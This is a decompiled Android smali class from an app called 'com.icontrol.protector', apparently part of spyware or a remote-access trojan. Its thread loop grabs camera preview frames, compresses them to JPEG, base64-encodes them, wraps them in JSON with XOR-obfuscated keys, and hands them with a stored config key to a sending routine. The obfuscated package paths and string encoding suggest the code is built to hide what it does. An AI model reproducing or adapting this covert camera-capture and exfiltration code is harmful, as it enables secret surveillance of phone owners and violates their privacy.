.class Lcom/icontrol/protector/CameraCap$a$a$a;
.super Ljava/lang/Thread;
.source "SourceFile"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/icontrol/protector/CameraCap$a$a;->f(La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/gl0;La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/m70;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic e:Lcom/icontrol/protector/CameraCap$a$a;


# direct methods
.method constructor <init>(Lcom/icontrol/protector/CameraCap$a$a;)V
    .locals 0

    iput-object p1, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    invoke-direct {p0}, Ljava/lang/Thread;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 14

    const/4 v0, 0x1

    :try_start_0
    sput-boolean v0, Lcom/icontrol/protector/CameraCap;->i:Z

    sput-boolean v0, Lcom/icontrol/protector/CameraCap;->q:Z

    iget-object v1, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    iget-object v1, v1, Lcom/icontrol/protector/CameraCap$a$a;->a:Lcom/icontrol/protector/CameraCap$a;

    iget-object v1, v1, Lcom/icontrol/protector/CameraCap$a;->e:Landroid/content/Context;

    const/4 v2, 0x5

    new-array v2, v2, [B

    fill-array-data v2, :array_0

    const/16 v3, 0x8

    new-array v4, v3, [B

    fill-array-data v4, :array_1

    invoke-static {v2, v4}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v2

    sget-object v4, Lcom/icontrol/protector/My_Configs;->CONS_KY:Ljava/lang/String;

    invoke-static {v1, v2, v4}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->b(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    :catch_0
    :goto_0
    sget-boolean v2, Lcom/icontrol/protector/CameraCap;->q:Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_5

    if-eqz v2, :cond_1

    const/4 v2, 0x0

    const/4 v4, 0x0

    :try_start_1
    invoke-static {}, Lcom/icontrol/protector/CameraCap;->h()Ljava/lang/Object;

    move-result-object v5

    monitor-enter v5
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1
    .catch Ljava/lang/OutOfMemoryError; {:try_start_1 .. :try_end_1} :catch_4

    :try_start_2
    iget-object v6, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    iget-object v6, v6, Lcom/icontrol/protector/CameraCap$a$a;->a:Lcom/icontrol/protector/CameraCap$a;

    iget-object v6, v6, Lcom/icontrol/protector/CameraCap$a;->f:Lcom/icontrol/protector/CameraCap;

    invoke-static {v6}, Lcom/icontrol/protector/CameraCap;->i(Lcom/icontrol/protector/CameraCap;)Ljava/util/List;

    move-result-object v6

    invoke-interface {v6}, Ljava/util/List;->size()I

    move-result v6

    if-lez v6, :cond_0

    iget-object v6, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    iget-object v6, v6, Lcom/icontrol/protector/CameraCap$a$a;->a:Lcom/icontrol/protector/CameraCap$a;

    iget-object v6, v6, Lcom/icontrol/protector/CameraCap$a;->f:Lcom/icontrol/protector/CameraCap;

    invoke-static {v6}, Lcom/icontrol/protector/CameraCap;->i(Lcom/icontrol/protector/CameraCap;)Ljava/util/List;

    move-result-object v6

    invoke-interface {v6, v2}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v6

    check-cast v6, [B
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_1

    :try_start_3
    iget-object v4, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    iget-object v4, v4, Lcom/icontrol/protector/CameraCap$a$a;->a:Lcom/icontrol/protector/CameraCap$a;

    iget-object v4, v4, Lcom/icontrol/protector/CameraCap$a;->f:Lcom/icontrol/protector/CameraCap;

    invoke-static {v4}, Lcom/icontrol/protector/CameraCap;->i(Lcom/icontrol/protector/CameraCap;)Ljava/util/List;

    move-result-object v4

    invoke-interface {v4, v2}, Ljava/util/List;->remove(I)Ljava/lang/Object;
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    move-object v4, v6

    goto :goto_1

    :catchall_0
    move-exception v4

    goto :goto_3

    :catchall_1
    move-exception v6

    move-object v13, v6

    move-object v6, v4

    move-object v4, v13

    goto :goto_3

    :cond_0
    :goto_1
    :try_start_4
    monitor-exit v5
    :try_end_4
    .catchall {:try_start_4 .. :try_end_4} :catchall_1

    :catch_1
    :goto_2
    move-object v6, v4

    goto :goto_4

    :goto_3
    :try_start_5
    monitor-exit v5
    :try_end_5
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    :try_start_6
    throw v4
    :try_end_6
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_6} :catch_2
    .catch Ljava/lang/OutOfMemoryError; {:try_start_6 .. :try_end_6} :catch_4

    :catch_2
    move-object v4, v6

    goto :goto_2

    :goto_4
    :try_start_7
    sget-object v4, Lcom/icontrol/protector/CameraCap;->g:Landroid/hardware/Camera;

    invoke-virtual {v4}, Landroid/hardware/Camera;->getParameters()Landroid/hardware/Camera$Parameters;

    move-result-object v4

    invoke-virtual {v4}, Landroid/hardware/Camera$Parameters;->getPreviewSize()Landroid/hardware/Camera$Size;

    move-result-object v5

    iget v11, v5, Landroid/hardware/Camera$Size;->width:I

    invoke-virtual {v4}, Landroid/hardware/Camera$Parameters;->getPreviewSize()Landroid/hardware/Camera$Size;

    move-result-object v4

    iget v4, v4, Landroid/hardware/Camera$Size;->height:I

    new-instance v12, Landroid/graphics/YuvImage;

    const/16 v7, 0x11

    const/4 v10, 0x0

    move-object v5, v12

    move v8, v11

    move v9, v4

    invoke-direct/range {v5 .. v10}, Landroid/graphics/YuvImage;-><init>([BIII[I)V

    new-instance v5, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v5}, Ljava/io/ByteArrayOutputStream;-><init>()V

    new-instance v6, Landroid/graphics/Rect;

    invoke-direct {v6, v2, v2, v11, v4}, Landroid/graphics/Rect;-><init>(IIII)V

    iget-object v4, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    iget-object v4, v4, Lcom/icontrol/protector/CameraCap$a$a;->a:Lcom/icontrol/protector/CameraCap$a;

    iget-object v4, v4, Lcom/icontrol/protector/CameraCap$a;->f:Lcom/icontrol/protector/CameraCap;

    invoke-static {v4}, Lcom/icontrol/protector/CameraCap;->j(Lcom/icontrol/protector/CameraCap;)I

    move-result v4

    invoke-virtual {v12, v6, v4, v5}, Landroid/graphics/YuvImage;->compressToJpeg(Landroid/graphics/Rect;ILjava/io/OutputStream;)Z

    invoke-virtual {v5}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v4
    :try_end_7
    .catch Ljava/lang/Exception; {:try_start_7 .. :try_end_7} :catch_4
    .catch Ljava/lang/OutOfMemoryError; {:try_start_7 .. :try_end_7} :catch_4

    :try_start_8
    invoke-static {v4, v2}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object v4

    new-instance v6, Lorg/json/JSONObject;

    invoke-direct {v6}, Lorg/json/JSONObject;-><init>()V

    const/4 v7, 0x4

    new-array v7, v7, [B

    fill-array-data v7, :array_2

    new-array v8, v3, [B

    fill-array-data v8, :array_3

    invoke-static {v7, v8}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v7

    const/4 v8, 0x3

    new-array v9, v8, [B

    fill-array-data v9, :array_4

    new-array v10, v3, [B

    fill-array-data v10, :array_5

    invoke-static {v9, v10}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v9

    invoke-virtual {v6, v7, v9}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    new-array v7, v8, [B

    fill-array-data v7, :array_6

    new-array v9, v3, [B

    fill-array-data v9, :array_7

    invoke-static {v7, v9}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v6, v7, v4}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    new-array v4, v8, [B

    fill-array-data v4, :array_8

    new-array v7, v3, [B

    fill-array-data v7, :array_9

    invoke-static {v4, v7}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v4

    new-array v7, v0, [B

    const/16 v8, 0x2a

    aput-byte v8, v7, v2

    new-array v2, v3, [B

    fill-array-data v2, :array_a

    invoke-static {v7, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v6, v4, v2}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    invoke-virtual {v6}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object v2

    iget-object v4, p0, Lcom/icontrol/protector/CameraCap$a$a$a;->e:Lcom/icontrol/protector/CameraCap$a$a;

    iget-object v4, v4, Lcom/icontrol/protector/CameraCap$a$a;->a:Lcom/icontrol/protector/CameraCap$a;

    iget-object v6, v4, Lcom/icontrol/protector/CameraCap$a;->f:Lcom/icontrol/protector/CameraCap;

    iget-object v4, v4, Lcom/icontrol/protector/CameraCap$a;->e:Landroid/content/Context;

    invoke-static {v6, v4, v2, v1}, Lcom/icontrol/protector/CameraCap;->k(Lcom/icontrol/protector/CameraCap;Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V
    :try_end_8
    .catch Ljava/lang/Exception; {:try_start_8 .. :try_end_8} :catch_3
    .catch Ljava/lang/OutOfMemoryError; {:try_start_8 .. :try_end_8} :catch_4

    :catch_3
    :try_start_9
    invoke-virtual {v5}, Ljava/io/ByteArrayOutputStream;->close()V
    :try_end_9
    .catch Ljava/lang/Exception; {:try_start_9 .. :try_end_9} :catch_4
    .catch Ljava/lang/OutOfMemoryError; {:try_start_9 .. :try_end_9} :catch_4

    :catch_4
    const-wide/16 v4, 0x1

    :try_start_a
    invoke-static {v4, v5}, Ljava/lang/Thread;->sleep(J)V
    :try_end_a
    .catch Ljava/lang/InterruptedException; {:try_start_a .. :try_end_a} :catch_0
    .catch Ljava/lang/Exception; {:try_start_a .. :try_end_a} :catch_5

    goto/16 :goto_0

    :catch_5
    move-exception v0

    invoke-virtual {v0}, Ljava/lang/Throwable;->printStackTrace()V

    :cond_1
    return-void

    nop

    :array_0
    .array-data 1
        -0x7at
        0x9t
        0x69t
        -0x57t
        0x23t
    .end array-data

    nop

    :array_1
    .array-data 1
        -0xct
        0x6ct
        0xdt
        -0xat
        0x48t
        0x6ct
        -0x7ft
        0x4dt
    .end array-data

    :array_2
    .array-data 1
        0x5et
        -0x36t
        -0x5et
        -0x59t
    .end array-data

    :array_3
    .array-data 1
        0x2at
        -0x4dt
        -0x2et
        -0x3et
        -0x5et
        0x56t
        -0x58t
        -0x35t
    .end array-data

    :array_4
    .array-data 1
        -0x3ct
        -0x5et
        0x3ct
    .end array-data

    :array_5
    .array-data 1
        -0x59t
        -0x3dt
        0x51t
        0x74t
        -0xct
        -0x1dt
        0x15t
        0x50t
    .end array-data

    :array_6
    .array-data 1
        -0x7at
        -0xbt
        -0x35t
    .end array-data

    :array_7
    .array-data 1
        -0x11t
        -0x68t
        -0x54t
        -0x7et
        -0x44t
        0xct
        -0x77t
        0x56t
    .end array-data

    :array_8
    .array-data 1
        0xet
        -0x7bt
        -0x3et
    .end array-data

    :array_9
    .array-data 1
        0x6dt
        -0x10t
        -0x48t
        0x4ct
        -0x1ct
        -0x7bt
        0x7et
        0x47t
    .end array-data

    :array_a
    .array-data 1
        0x5ct
        0x4ct
        0x5ct
        -0x7t
        0x1dt
        -0x11t
        0x6ct
        0x6t
    .end array-data
.end method
